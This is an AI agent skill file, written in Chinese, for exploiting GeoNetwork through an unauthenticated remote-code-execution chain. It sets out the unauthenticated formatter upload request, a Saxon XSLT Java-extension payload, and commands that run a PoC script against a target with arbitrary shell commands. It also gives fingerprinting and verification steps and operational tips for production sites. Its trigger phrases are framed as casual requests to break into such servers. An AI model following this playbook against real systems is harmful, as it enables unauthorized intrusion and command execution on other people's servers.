---
name: geonetwork-preauth-rce-2026
aliases: ["那个地理目录系统能RCE", "地理元数据站能打穿", "地理服务器那套未授权能打吗", "地图目录站不用登录能执行命令", "那个元数据管理站有洞没"]
description: "Use when 目标跑 GeoNetwork（未认证 RCE 链）。"
version: 1.0.0
tags: [geonetwork, geoserver, cve-2026-63219, cve-2026-58400, 63219, 58400, unauth, preauth, rce, formatter, upload, xsl, xslt, saxon, java-extension, spring, java, 4-4-11, formatteradminapi, preauthorize, geospatial, metadata-catalog]
---

# GeoNetwork 未认证 RCE 链（CVE-2026-63219 + CVE-2026-58400）

```
影响：GeoNetwork <= 4.4.11.0（Java / Spring）
前置：无需登录，只要 HTTP 可达
链：未认证上传 .xsl → Saxon XSLT Java 扩展执行 → RCE
```

| CVE | 类型 | CVSS | 组件 |
|---|---|---|---|
| CVE-2026-63219 | 缺少授权（formatter 上传） | 8.6 | `FormatterAdminApi` |
| CVE-2026-58400 | Saxon XSLT Java 扩展执行 | 9.1 | Saxon-HE |

## 根因

**`FormatterAdminApi.uploadFormatter()` 少了一个 `@PreAuthorize`。**
整个 admin API 的每个端点都有，就这个漏了 → 未认证可以直接 POST `.xsl`：

```
POST /geonetwork/srv/api/formatters/<name>
Content-Type: multipart/form-data

<xsl 文件内容>
```

落到磁盘：`/var/lib/geonetwork/data/formatter/<name>/view.xsl`

然后任何访问该 formatter 的请求会走 Saxon 编译 → XSLT 里写 Java 扩展就能执行：

```xml
<xsl:stylesheet xmlns:rt="java:java.lang.Runtime" version="2.0">
  <xsl:template match="/">
    <xsl:value-of select="rt:getRuntime()"/>
  </xsl:template>
</xsl:stylesheet>
```

## 执行

```bash
cd TGSEC-Qtzuu/domains/0day-exploits/gh-2026-batch/BridgerAlderson__GeoNetwork-PreAuth-RCE-PoC
python3 geonetwork_preauth_rce.py https://TARGET/ --check
python3 geonetwork_preauth_rce.py https://TARGET/ --cmd "id"
```

## 判据

```
L1  POST /geonetwork/srv/api/formatters/<任意名> 返回 200/201（正常应 401/403）
L2  访问对应 formatter 触发 XSLT 编译错误页 → Saxon 引擎在跑
L3  --cmd 回显 id 输出
```

## 指纹

```
/geonetwork/srv/ 路径
X-Powered-By / 错误页出现 GeoNetwork
/geonetwork/srv/api/formatters 探一下
```

## 坑

- GeoNetwork 常跟 GeoServer 同装机，但**这是两回事**：GeoNetwork 是元数据目录，别拿 GeoServer 的洞硬套。
- XSLT Java 扩展可能被 `javax.xml.accessExternalStylesheet` 限制；先 `--check` 看编译是否真的走 Saxon-HE。
- 上传的 formatter 名字要唯一，重名会覆盖别人的（生产站别用常见名）。

## 关联

`webapp-rce-pack-2026`、`infra-app-rce-pack-2026`、`deser-miss-pack-2026`（同为 Java 侧链）。
